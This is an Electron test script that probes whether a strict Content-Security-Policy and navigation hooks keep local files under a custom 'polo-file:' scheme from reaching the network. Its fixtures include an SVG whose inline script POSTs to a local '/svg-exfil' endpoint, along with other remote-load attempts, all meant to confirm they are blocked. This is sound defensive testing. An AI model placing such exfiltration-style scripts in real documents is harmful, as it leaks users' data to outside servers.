'use strict'
// P3 supplementary probe (after review round 4) — throwaway, not repo code.
// Run: cd <dev worktree> && node_modules/.bin/electron <this file>
//
//  S1  What do polo-file: requests initiated from srcdoc / about:blank frames look like in
//      session.webRequest.onBeforeRequest (frame.url / referrer)?
//  S2  will-frame-navigate: which fields does the event carry (url / isMainFrame / frame / initiator),
//      and does preventDefault() stop a remote child frame?
//  S3  A full CSP on the HTML response: which remote loads are blocked (script, img, iframe, object,
//      embed, fetch, sendBeacon, form post), and do local css/js/img, inline script, local iframe and
//      srcdoc still work?
//  S4  Is the CSP honoured on a non-HTML document (svg) served as a top-level document?
const { app, BrowserWindow, protocol, session } = require('electron')
const fs = require('fs')
const http = require('http')
const path = require('path')

const BASE = __dirname
const SITE = path.join(BASE, 'site2')
const PARTITION = 'browser-file-tab'
const FULL_CSP = [
  "default-src polo-file: data: blob:",
  "script-src polo-file: 'unsafe-inline'",
  "style-src polo-file: 'unsafe-inline'",
  "img-src polo-file: data: blob:",
  "font-src polo-file: data:",
  "connect-src polo-file:",
  "frame-src polo-file:",
  "object-src 'none'",
  "base-uri 'none'",
  "form-action 'none'",
].join('; ')

const log = (tag, obj) => console.log(tag + ' ' + JSON.stringify(obj))
const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
app.on('window-all-closed', () => {})

protocol.registerSchemesAsPrivileged([
  { scheme: 'polo-file', privileges: { standard: true, secure: false, supportFetchAPI: true, corsEnabled: false, stream: true } },
])

const toPath = (urlStr) => '/' + new URL(urlStr).pathname.split('/').filter(Boolean).map(decodeURIComponent).join('/')
const MIME = { '.html': 'text/html; charset=utf-8', '.css': 'text/css', '.js': 'text/javascript', '.json': 'application/json', '.svg': 'image/svg+xml' }

async function handle(request) {
  const raw = toPath(request.url)
  const p = fs.existsSync(raw) ? fs.realpathSync(raw) : raw
  if (!(p === SITE || p.startsWith(SITE + path.sep))) return new Response('forbidden', { status: 403 })
  if (!fs.existsSync(p) || fs.statSync(p).isDirectory()) return new Response('not found', { status: 404 })
  const headers = { 'content-type': MIME[path.extname(p)] || 'application/octet-stream' }
  if (path.extname(p) === '.html' && p.includes(path.sep + 'full' + path.sep)) headers['content-security-policy'] = FULL_CSP
  if (path.extname(p) === '.svg') headers['content-security-policy'] = FULL_CSP
  return new Response(fs.readFileSync(p), { status: 200, headers })
}

let hits = 0
const hitPaths = []
function writeFixtures(port) {
  fs.rmSync(SITE, { recursive: true, force: true })
  for (const d of ['plain', 'full', 'sub']) fs.mkdirSync(path.join(SITE, d), { recursive: true })
  const remote = `http://127.0.0.1:${port}`
  // S1 + S2 page: no CSP, so the remote iframe loads and we can inspect events / request shapes.
  const plain = `<!doctype html><html><head><meta charset="utf-8"></head><body>
<iframe id="f1" src="../sub/frame.html"></iframe>
<iframe id="f2" src="${remote}/remote.html"></iframe>
<iframe id="sd" srcdoc="&lt;script&gt;fetch('../srcdoc.json').then(r => r.text()).then(t => { window.__r = 'ok:' + t.slice(0, 12) }).catch(e => { window.__r = 'err:' + e.message })&lt;/script&gt;"></iframe>
<iframe id="ab" src="about:blank"></iframe>
<script>
window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push(e.effectiveDirective + ' ' + e.blockedURI));
window.__ab = null; document.getElementById('ab').contentWindow.fetch('../blank.json').then(r => r.text()).then(t => { window.__ab = 'ok:' + t.slice(0, 12) }).catch(e => { window.__ab = 'err:' + e.message });
</script></body></html>`
  // S3 page: served with the full CSP.
  const full = `<!doctype html><html><head><meta charset="utf-8">
<link rel="stylesheet" href="../style.css">
<script src="${remote}/remote.js"></script>
<style>h1 { text-decoration: underline }</style>
</head><body>
<h1 id="t">full</h1><script src="../app.js"></script><img id="img" src="../img.svg" width="20" height="20"><img id="rimg" src="${remote}/pixel.png" width="1" height="1">
<object data="${remote}/remote.html" width="10" height="10"></object><embed src="${remote}/remote.html" width="10" height="10">
<iframe id="f1" src="../sub/frame.html"></iframe><iframe id="f2" src="${remote}/remote.html"></iframe>
<iframe id="sd" srcdoc="<p>srcdoc</p>"></iframe>
<form id="frm" action="${remote}/form" method="post"><input name="a" value="1"></form>
<script>
window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push(e.effectiveDirective + ' ' + e.blockedURI.slice(0, 40)));
window.__r = {};
const rec = (k, p) => p.then(r => 'status:' + r.status).then(t => { window.__r[k] = 'ok:' + t }).catch(e => { window.__r[k] = 'err:' + e.message });
rec('localFetch', fetch('../data.json'));
rec('remoteFetch', fetch('${remote}/x'));
rec('remoteXhr', new Promise((res, rej) => { const x = new XMLHttpRequest(); x.open('GET', '${remote}/xhr'); x.onload = () => res(x); x.onerror = () => rej(new Error('xhr error')); x.send() }));
rec('remoteJsonpScript', new Promise((res, rej) => { const s = document.createElement('script'); s.src = '${remote}/dyn.js'; s.onload = () => res({ status: 'loaded' }); s.onerror = () => rej(new Error('script error')); document.body.appendChild(s) }));
window.__r.beacon = navigator.sendBeacon('${remote}/beacon', 'x');
document.getElementById('frm').submit();
</script></body></html>`
  fs.writeFileSync(path.join(SITE, 'plain', 'index.html'), plain)
  fs.writeFileSync(path.join(SITE, 'full', 'index.html'), full)
  fs.writeFileSync(path.join(SITE, 'style.css'), 'body{background:#eee}h1{color:rgb(1,2,3)}')
  fs.writeFileSync(path.join(SITE, 'app.js'), 'document.getElementById("t").dataset.js = "ran"')
  fs.writeFileSync(path.join(SITE, 'img.svg'), '<svg xmlns="http://www.w3.org/2000/svg" width="20" height="20"><rect width="20" height="20" fill="red"/></svg>')
  for (const n of ['data', 'srcdoc', 'blank']) fs.writeFileSync(path.join(SITE, n + '.json'), JSON.stringify({ hello: 'world' }))
  fs.writeFileSync(path.join(SITE, 'sub', 'frame.html'), `<!doctype html><p>frame</p><a id="lnk" href="http://127.0.0.1:${port}/remote.html">remote</a><a id="lnk2" href="other.html">local</a>`)
  fs.writeFileSync(path.join(SITE, 'sub', 'other.html'), '<!doctype html><p>other</p>')
  // S4: an SVG served as a document with the full CSP — its inline script must not reach the network.
  fs.writeFileSync(path.join(SITE, 'doc.svg'), `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><script>fetch('${remote}/svg-exfil', { method: 'POST', body: 'x' }).then(() => { window.__svg = 'reached' }).catch(e => { window.__svg = 'blocked:' + e.message })</script><rect width="100" height="100" fill="blue"/></svg>`)
}

async function withWindow(partition, fn) {
  const win = new BrowserWindow({ show: false, width: 400, height: 300, webPreferences: { partition, sandbox: true, contextIsolation: true, nodeIntegration: false } })
  try {
    return await fn(win.webContents)
  } finally {
    win.destroy()
  }
}
const js = (wc, code) => wc.executeJavaScript(code, true)

async function main() {
  const server = http.createServer((req, res) => {
    hits += 1
    hitPaths.push(req.method + ' ' + req.url)
    res.writeHead(200, { 'content-type': req.url.endsWith('.png') ? 'image/png' : req.url.endsWith('.js') ? 'text/javascript' : 'text/html; charset=utf-8' })
    if (req.url.endsWith('.png')) { res.end(Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64')); return }
    if (req.url.endsWith('.js')) { res.end('window.__remoteJs = "ran"'); return }
    res.end('<!doctype html><script>window.__r = "remote-frame-ran"; fetch("polo-file://local' + SITE + '/data.json").then(r => r.text()).then(t => { window.__rf = "ok:" + t.slice(0, 12) }).catch(e => { window.__rf = "err:" + e.message })</script>')
  })
  await new Promise((r) => server.listen(0, '127.0.0.1', r))
  const port = server.address().port
  writeFixtures(port)

  const fileSession = session.fromPartition(PARTITION)
  fileSession.protocol.handle('polo-file', handle)
  const wr = []
  let BLOCK_REMOTE_FRAMES = false
  fileSession.webRequest.onBeforeRequest((details, callback) => {
    wr.push({ url: details.url.replace(SITE, '<SITE>'), webContentsId: details.webContentsId, resourceType: details.resourceType, frameUrl: details.frame ? details.frame.url.replace(SITE, '<SITE>') : null, referrer: details.referrer.replace(SITE, '<SITE>') })
    callback({})
  })
  log('setup', { electron: process.versions.electron, port })

  // S1 + S2 — request shapes from srcdoc / about:blank frames; will-frame-navigate fields
  for (const block of [false, true]) {
    BLOCK_REMOTE_FRAMES = block
    await withWindow(PARTITION, async (wc) => {
      const wrBefore = wr.length
      const hitsBefore = hits
      const frameNav = []
      wc.on('will-frame-navigate', (event) => {
        frameNav.push({ url: event.url.replace(SITE, '<SITE>'), isMainFrame: event.isMainFrame, isSameDocument: event.isSameDocument, frame: event.frame ? event.frame.url.replace(SITE, '<SITE>') : null, initiator: event.initiator ? event.initiator.url.replace(SITE, '<SITE>') : null, ownKeys: Object.keys(event) })
        if (block && /^https?:/.test(event.url)) event.preventDefault()
      })
      await wc.loadURL('polo-file://local' + SITE + '/plain/index.html')
      await sleep(1800)
      const state = await js(wc, `({
        srcdocFetch: document.getElementById('sd').contentWindow.__r,
        aboutBlankFetch: window.__ab,
        remoteFrame: (() => { try { return !!document.getElementById('f2').contentWindow.__r } catch (e) { return 'unreadable' } })(),
        frames: Array.from(document.querySelectorAll('iframe')).map(f => { try { return f.contentWindow.location.href } catch (e) { return 'cross-origin:' + f.src.slice(0, 30) } }),
      })`)
      log('S1/S2 ' + (block ? 'block-remote-frames' : 'observe'), {
        httpServerHits: hits - hitsBefore,
        state,
        willFrameNavigate: frameNav,
        webRequest: wr.slice(wrBefore).map((e) => ({ ...e, frameUrl: e.frameUrl === null ? null : e.frameUrl })),
      })
    })
  }

  // S3 — full CSP
  await withWindow(PARTITION, async (wc) => {
    const hitsBefore = hits
    const consoleMsgs = []
    wc.on('console-message', (e) => { if (e.level >= 2) consoleMsgs.push(e.message.slice(0, 160)) })
    try {
      await wc.loadURL('polo-file://local' + SITE + '/full/index.html')
    } catch (e) {
      log('S3 note', { loadUrlRejected: String(e.message).slice(0, 120) })
    }
    await sleep(2500)
    const state = await js(wc, `({
      js: document.getElementById('t').dataset.js,
      color: getComputedStyle(document.querySelector('h1')).color,
      underline: getComputedStyle(document.querySelector('h1')).textDecorationLine,
      img: document.getElementById('img').naturalWidth,
      remoteImg: document.getElementById('rimg').naturalWidth,
      remoteJs: window.__remoteJs || 'not-run',
      localFrame: (() => { try { return document.getElementById('f1').contentDocument.body.textContent } catch (e) { return 'ERR ' + e.message } })(),
      remoteFrame: (() => { try { return document.getElementById('f2').contentDocument && 'readable' } catch (e) { return 'blocked-or-cross-origin' } })(),
      srcdocFrame: document.getElementById('sd').contentDocument.body.textContent,
      r: window.__r,
      csp: window.__csp,
      url: location.href,
    })`)
    log('S3 full-csp', { httpServerHits: hits - hitsBefore, httpPaths: hitPaths.slice(-Math.max(0, hits - hitsBefore)), state, consoleErrors: consoleMsgs.slice(0, 12) })
  })

  // S5 — links inside a LOCAL child frame (parent and child both carry the full CSP):
  // does will-frame-navigate fire for an http target (so we can open a web tab), and for a
  // polo-file target (so we can route it to openFile)?
  await withWindow(PARTITION, async (wc) => {
    const hitsBefore = hits
    const frameNav = []
    wc.on('will-frame-navigate', (event) => {
      frameNav.push({ url: event.url.replace(SITE, '<SITE>'), isMainFrame: event.isMainFrame, initiator: event.initiator ? event.initiator.url.replace(SITE, '<SITE>') : null })
      if (!event.url.startsWith('polo-file://')) event.preventDefault()
    })
    try {
      await wc.loadURL('polo-file://local' + SITE + '/full/index.html')
    } catch (e) {
      log('S5 note', { loadUrlRejected: String(e.message).slice(0, 120) })
    }
    await sleep(1500)
    const frame = wc.mainFrame.frames.find((f) => f.url.endsWith('/sub/frame.html'))
    const clicks = {}
    if (frame) {
      try {
        await frame.executeJavaScript("document.getElementById('lnk').click()")
      } catch (e) {
        clicks.http = 'ERR ' + String(e && e.message)
      }
      await sleep(1200)
      clicks.afterHttp = frame.url.replace(SITE, '<SITE>')
      try {
        await frame.executeJavaScript("document.getElementById('lnk2').click()")
      } catch (e) {
        clicks.local = 'ERR ' + String(e && e.message)
      }
      await sleep(1200)
      clicks.afterLocal = frame.url.replace(SITE, '<SITE>')
    }
    log('S5 links-in-local-frame', { frameFound: !!frame, httpServerHits: hits - hitsBefore, frameNav, clicks, childFrames: wc.mainFrame.frames.map((f) => f.url.replace(SITE, '<SITE>')) })
  })

  // S4 — CSP on an SVG document
  await withWindow(PARTITION, async (wc) => {
    const hitsBefore = hits
    await wc.loadURL('polo-file://local' + SITE + '/doc.svg')
    await sleep(1500)
    log('S4 svg-document', { httpServerHits: hits - hitsBefore, scriptResult: await js(wc, 'window.__svg || "script-did-not-run"') })
  })

  server.close()
  app.exit(0)
}

app.whenReady().then(main).catch((e) => {
  log('FATAL', { error: String(e && e.message !== undefined ? e.message : e), stack: String(e && e.stack).slice(0, 600) })
  app.exit(1)
})
